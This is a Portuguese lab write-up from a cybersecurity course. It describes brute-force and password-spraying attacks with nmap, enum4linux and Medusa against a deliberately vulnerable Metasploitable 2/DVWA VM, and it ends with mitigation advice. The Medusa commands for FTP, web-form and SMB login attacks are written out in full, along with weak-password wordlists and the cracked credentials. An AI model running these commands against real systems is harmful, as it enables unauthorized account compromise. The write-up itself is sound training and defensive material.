# 🛡️ Laboratório Prático: Ataques de Força Bruta e Password Spraying com Kali Linux, Medusa e Metasploitable 2

## 📌 Objetivo do Projeto
Documentar a execução prática de testes de invasão simulados utilizando **Kali Linux**, **Nmap**, **Enum4linux** e **Medusa** contra o ambiente intencionalmente vulnerável **Metasploitable 2** (incluindo a aplicação **DVWA**), desenvolvido com base nas aulas do curso **Santander - Cibersegurança do Zero à Prática**. O objetivo é demonstrar na prática a exploração de credenciais fracas nos protocolos **FTP**, **HTTP (Web Form)** e **SMB**, além de apresentar contramedidas técnicas para mitigação.

> **⚠️ Aviso Ético:** Todos os testes foram realizados exclusivamente em ambiente virtualizado e isolado (*Host-Only*), com fins estritamente educacionais.

---

## 🏗️ 1. Configuração do Ambiente Virtualizado
O laboratório foi estruturado no **Oracle VirtualBox** utilizando uma rede interna isolada (**Host-Only**) na sub-rede `192.168.56.0/24`, garantindo comunicação direta entre as VMs sem expor serviços vulneráveis à rede externa.

| Papel | Máquina Virtual | Sistema Operacional | Endereço IP |
| :--- | :--- | :--- | :--- |
| **Atacante** | Kali Linux | Kali Linux (64-bit) | `192.168.56.101` *(ou `.103`)* |
| **Alvo** | Metasploitable 2 | Ubuntu 8.04 (32-bit) | `192.168.56.102` |

---

## 🔍 2. Reconhecimento e Mapeamento de Portas (Nmap)
Para identificar os serviços ativos e suas respectivas versões no alvo (`192.168.56.102`), executamos uma varredura direcionada às portas padrão de FTP, SSH, HTTP e SMB:

```bash
nmap -sV -p 21,22,80,445,139 192.168.56.102
```

![Varredura de portas e serviços com Nmap](images01-nmap-scan.png)

**Serviços mapeados no alvo:**
* **21/tcp:** FTP (`vsftpd`)
* **22/tcp:** SSH (`OpenSSH`)
* **80/tcp:** HTTP (`Apache httpd` — hospedando o DVWA)
* **139/tcp e 445/tcp:** SMB (`Samba smbd`)

---

## ⚔️ 3. Execução dos Ataques Simulados com Medusa

### Cenário 1: Força Bruta no Protocolo FTP (Porta 21)
Inicialmente, utilizamos o comando `echo -e` para gerar duas wordlists simples: uma contendo nomes de usuários comuns (`users.txt`) e outra com senhas fracas (`pass.txt`). Em seguida, executamos o **Medusa** contra o serviço FTP utilizando **6 threads simultâneas (`-t 6`)**:

```bash
# Criação da wordlist de usuários
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt

# Criação da wordlist de senhas
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt

# Execução da força bruta no FTP com 6 threads
medusa -h 192.168.56.102 -U users.txt -P pass.txt -M ftp -t 6
```

![Criação das wordlists e ataque de força bruta no FTP com Medusa](images02-medusa-ftp.png)

* **Validação:** O Medusa identificou com sucesso as credenciais válidas (`msfadmin:msfadmin` e `user:user`), permitindo o acesso ao servidor via cliente FTP (`ftp 192.168.56.102`).

---

### Cenário 2: Automação de Tentativas em Formulário Web (DVWA)
Para testar a aplicação web **DVWA** (`http://192.168.56` / `index.php`), utilizamos o módulo `http` do Medusa configurado para enviar requisições `POST` automatizadas com **6 threads simultâneas (`-t 6`)**:

```bash
medusa -h 192.168.56.102 -U users.txt -P pass.txt -M http -m PAGE:'/dvwa/login.php' -m FORM:'username=^USER^&password=^PASS^&Login=Login' -m 'FAIL=Login failed' -t 6
```

* **Parâmetros utilizados:**
  * `PAGE`: Caminho do formulário de autenticação (`/dvwa/login.php`).
  * `FORM`: Estrutura dos parâmetros enviados via `POST`, substituindo `^USER^` e `^PASS^` pelos valores das wordlists.
  * `FAIL`: String de erro retornada pela aplicação (`Login failed`) usada para identificar tentativas inválidas.
* **Validação:** O Medusa detectou a credencial `admin:password`, permitindo o acesso autenticado ao painel em `http://192.168.56`.

---

### Cenário 3: Enumeração de Usuários e Password Spraying em SMB (Portas 139/445)
Para explorar o protocolo SMB de forma direcionada, realizamos primeiro a enumeração completa do sistema alvo com o **`enum4linux`**, salvando a saída no arquivo `enum4_output.txt` para análise posterior:

```bash
# Enumeração completa via SMB e salvamento do resultado
enum4linux -a 192.168.56.102 | tee enum4_output.txt
```

![Enumeração de usuários e compartilhamentos via SMB com enum4linux](images03-enum4linux.png)

Com base nos usuários válidos identificados na leitura do arquivo `enum4_output.txt` (`user`, `msfadmin`, `service`), criamos listas específicas para simular um ataque de **Password Spraying** no módulo `smbnt`, configurando o Medusa para testar **2 usuários simultaneamente (`-t 2`)** com suporte para até **50 hosts em paralelo (`-T 50`)**:

```bash
# Leitura do arquivo gerado para identificar contas válidas
less enum4_output.txt

# Criação da lista de usuários enumerados no SMB
echo -e "user\nmsfadmin\nservice" > smb_users.txt

# Criação da lista de senhas para spraying
echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt

# Execução do Password Spraying via módulo smbnt
medusa -h 192.168.56.102 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
```

![Análise da enumeração e ataque de Password Spraying no SMB com Medusa](images04-medusa-smb.png)

* **Validação:** Identificação das contas válidas (`msfadmin:msfadmin`, `user:user` e `service:service`), validada pela listagem de compartilhamentos via `smbclient -L //192.168.56.102 -U msfadmin`.

---

## 🛡️ 4. Recomendações de Prevenção e Mitigação

Com base nas vulnerabilidades exploradas nos três cenários, recomendam-se as seguintes medidas de defesa:

1. **Bloqueio de Contas e Limitação de Taxa (*Rate Limiting*):**
   * Configurar políticas de bloqueio temporário após um número limite de falhas consecutivas (ex.: 5 tentativas) e atrasos progressivos entre requisições.
   * Implementar ferramentas como o **Fail2Ban** para banir automaticamente endereços IP que gerem múltiplas falhas de autenticação nos logs de FTP, HTTP ou SMB.
2. **Política de Senhas Fortes:**
   * Eliminar senhas padrão ou iguais ao nome de usuário (`msfadmin`, `user`, `service`) e exigir senhas complexas com no mínimo 12 caracteres.
3. **Autenticação Multifator (MFA / 2FA):**
   * Exigir um segundo fator de validação em aplicações web e serviços críticos, impedindo o acesso mesmo se a senha for descoberta.
4. **Proteção em Aplicações Web (HTTP):**
   * Implementar **CAPTCHA** após tentativas inválidas, tokens **Anti-CSRF** dinâmicos por requisição e regras de **WAF (Web Application Firewall)** para bloquear automações.
5. **Hardening dos Serviços FTP e SMB:**
   * Substituir o **FTP** (tráfego em texto claro) por **SFTP** ou **FTPS**.
   * No **SMB**, desabilitar sessões anônimas (*Null Sessions*) para impedir a enumeração de usuários via `enum4linux`, desativar o protocolo legado SMBv1 e restringir o acesso às portas 139/445 via firewall.
6. **Monitoramento e Alertas (SIEM):**
   * Centralizar logs de autenticação para detectar picos de tentativas falhas de login em curto intervalo de tempo.

---

## 💡 5. Aprendizados e Reflexões
* **Importância do reconhecimento prévio:** O uso combinado de `nmap` e `enum4linux` permitiu mapear exatamente quais portas estavam abertas e quais usuários existiam no sistema antes de disparar o Medusa, tornando os testes muito mais precisos.
* **Sintaxe e controle de concorrência:** Compreender a diferença entre threads por host (`-t`) e hosts em paralelo (`-T`), além do mapeamento de formulários HTTP (`PAGE`, `FORM`, `FAIL`), é essencial para evitar bloqueios e falsos negativos durante auditorias de segurança.
* **Defesa em profundidade:** Ficou evidente que senhas previsíveis aliadas à ausência de *rate limiting* permitem o comprometimento rápido de múltiplos serviços em uma mesma máquina.
